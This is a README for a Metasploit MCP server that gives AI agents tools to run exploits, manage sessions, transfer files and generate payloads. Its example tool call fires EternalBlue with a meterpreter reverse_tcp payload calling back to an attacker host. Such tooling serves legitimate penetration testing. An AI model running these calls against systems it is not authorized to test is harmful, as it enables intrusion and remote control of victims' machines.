# Simplified Metasploit MCP Server

A clean, easy-to-use MCP (Model Context Protocol) server that provides comprehensive Metasploit functionality without the complexity of SSE/FastAPI.

> **Fork note**: extended from [sideffect263/metasploit-mcp](https://github.com/sideffect263/metasploit-mcp) with database tools, workspace management, module option inspection, pre-exploitation checks and required-option validation (v1.1.0), then session journal, meterpreter file actions, screenshot and workspace reports with a confined file exchange zone (v1.2.0).

## Features

- **Simple Setup**: Pure MCP implementation using stdio transport
- **Comprehensive Coverage**: All essential Metasploit functions
- **Easy Integration**: Works with any MCP-compatible client
- **Clean API**: JSON-based responses with clear error handling
- **No Web Dependencies**: No FastAPI/SSE complexity

## Available Tools

### Core Functions
- `list_exploits` - List available exploits with search filtering
- `list_payloads` - List available payloads with platform/arch filtering
- `get_exploit_info` - Get detailed information about specific exploits

### Exploitation
- `run_exploit` - Execute exploit modules with payload configuration
- `run_auxiliary` - Run auxiliary modules (scanners, etc.)
- `run_post_module` - Execute post-exploitation modules

### Session Management
- `list_sessions` - List all active sessions
- `interact_session` - Send commands to sessions and get output

### Session Journal & Meterpreter Actions (new in this fork, v1.2.0)
- `session_read_journal` - Re-read a session's accumulated output since last read (bounded 1 MB in-memory journal, `from_start` to re-read everything)
- `session_clear_journal` - Clear a session's journal
- `session_upload` - Upload a file from the ExchangeZone (`share/files/`) to the target
- `session_download` - Download a file from the target into the ExchangeZone
- `session_screenshot` - Screenshot the target (Windows targets); saved into the ExchangeZone

All agent-supplied paths are resolved inside the ExchangeZone (`share/`): absolute paths, `..` and symlinks escaping it are refused.

### Reports (new in this fork, v1.2.0)
- `generate_report` - Read-only Markdown report of a workspace (hosts, services, vulns, notes, loots) written to `share/reports/`

Known limitations (verified against msfrpcd 6.5.13): the msfrpcd ring-buffer RPC is dead code, so the journal is server-side and only covers commands sent through this server; `generate_payload` only produces the raw stager (pymetasploit3 ignores the format parameter — use msfvenom for binaries); `screenshot` is unsupported by the Linux meterpreter.

### Payload Generation
- `generate_payload` - Generate payloads in various formats
- `start_handler` - Start payload handlers/listeners

### Job Management
- `list_jobs` - List active background jobs
- `stop_job` - Stop running jobs

### Module Inspection & Pre-exploitation (new in this fork)
- `get_module_options` - Detailed info and options for any module type (exploit, auxiliary, post, payload), with required options highlighted
- `check_exploit` - Run an exploit's `check` against a target without exploiting it (not all exploits implement check)

### Database & Workspaces (new in this fork)
Requires the Metasploit database to be initialized (`msfdb init`).
- `list_workspaces` - List all database workspaces
- `switch_workspace` - Switch the active workspace
- `db_hosts` - List recorded hosts
- `db_services` - List recorded services
- `db_vulns` - List recorded vulnerabilities
- `db_notes` - List recorded notes

### Safety improvements (new in this fork)
- `run_exploit` validates required module options before executing and returns an explicit error listing what is missing

## Prerequisites

1. **Metasploit Framework** installed and running
2. **msfrpcd** service running:
   ```bash
   msfrpcd -P yourpassword -S -a 127.0.0.1 -p 55553
   ```

## Installation

1. Clone or download the server files
2. Install dependencies:
   ```bash
   pip install -r requirements.txt
   ```

## Configuration

Set environment variables for Metasploit connection:

```bash
export MSF_PASSWORD="yourpassword"  # Default: msf
export MSF_SERVER="127.0.0.1"       # Default: 127.0.0.1
export MSF_PORT="55553"              # Default: 55553
export MSF_SSL="false"               # Default: false
```

## Usage

### Start the Server
```bash
python metasploit_mcp_server.py
```

The server will:
1. Test connection to Metasploit
2. Start the MCP server on stdio
3. Wait for client connections

### Example Usage (with MCP client)

```python
# List exploits containing "smb"
{
  "tool": "list_exploits",
  "arguments": {
    "search": "smb",
    "limit": 10
  }
}

# Get exploit information
{
  "tool": "get_exploit_info", 
  "arguments": {
    "exploit_name": "windows/smb/ms17_010_eternalblue"
  }
}

# Run an exploit
{
  "tool": "run_exploit",
  "arguments": {
    "exploit_name": "windows/smb/ms17_010_eternalblue",
    "target": "192.168.1.100",
    "payload": "windows/meterpreter/reverse_tcp",
    "lhost": "192.168.1.50",
    "lport": 4444
  }
}

# List active sessions
{
  "tool": "list_sessions",
  "arguments": {}
}

# Interact with a session
{
  "tool": "interact_session",
  "arguments": {
    "session_id": 1,
    "command": "sysinfo"
  }
}
```

## Tool Reference

### list_exploits
- **search** (optional): Filter exploits by name
- **limit** (optional): Max results (default: 50)

### list_payloads  
- **platform** (optional): Filter by platform (windows, linux, etc.)
- **arch** (optional): Filter by architecture (x86, x64, etc.)
- **limit** (optional): Max results (default: 50)

### run_exploit
- **exploit_name**: Name of exploit module
- **target**: Target IP/hostname
- **payload**: Payload to use
- **lhost**: Your IP for reverse connections
- **lport**: Your port for reverse connections
- **options** (optional): Additional exploit options

### run_auxiliary
- **module_name**: Name of auxiliary module
- **options**: Module options (RHOSTS, RPORT, etc.)

### interact_session
- **session_id**: ID of target session
- **command**: Command to execute

### generate_payload
- **payload_type**: Type of payload
- **format** (optional): Output format (exe, raw, python, etc.)
- **lhost**: Your IP
- **lport**: Your port
- **options** (optional): Additional payload options

### start_handler
- **payload_type**: Payload type to handle
- **lhost**: Listen IP
- **lport**: Listen port
- **options** (optional): Additional handler options

## Error Handling

All tools return JSON responses with:
- **Success**: Results in structured format
- **Errors**: Clear error messages with context

## Troubleshooting

1. **Connection Failed**: Check if msfrpcd is running and credentials are correct
2. **Module Not Found**: Verify module names match Metasploit's naming
3. **Permission Denied**: Ensure proper permissions for payload generation

## Security Notes

- Only run on trusted networks
- Use strong passwords for msfrpcd
- Consider firewall rules for RPC access
- Be aware of legal and ethical implications

## Differences from Original Server

This simplified version:
- ✅ Uses standard MCP stdio transport (no SSE complexity)
- ✅ Simpler codebase and maintenance
- ✅ JSON-only responses (no HTML/web interface)
- ✅ Direct pymetasploit3 integration
- ✅ Better error handling and logging
- ❌ No web interface or REST API
- ❌ No advanced session management features
- ❌ No payload file serving

## License

Use responsibly and in accordance with applicable laws and regulations. 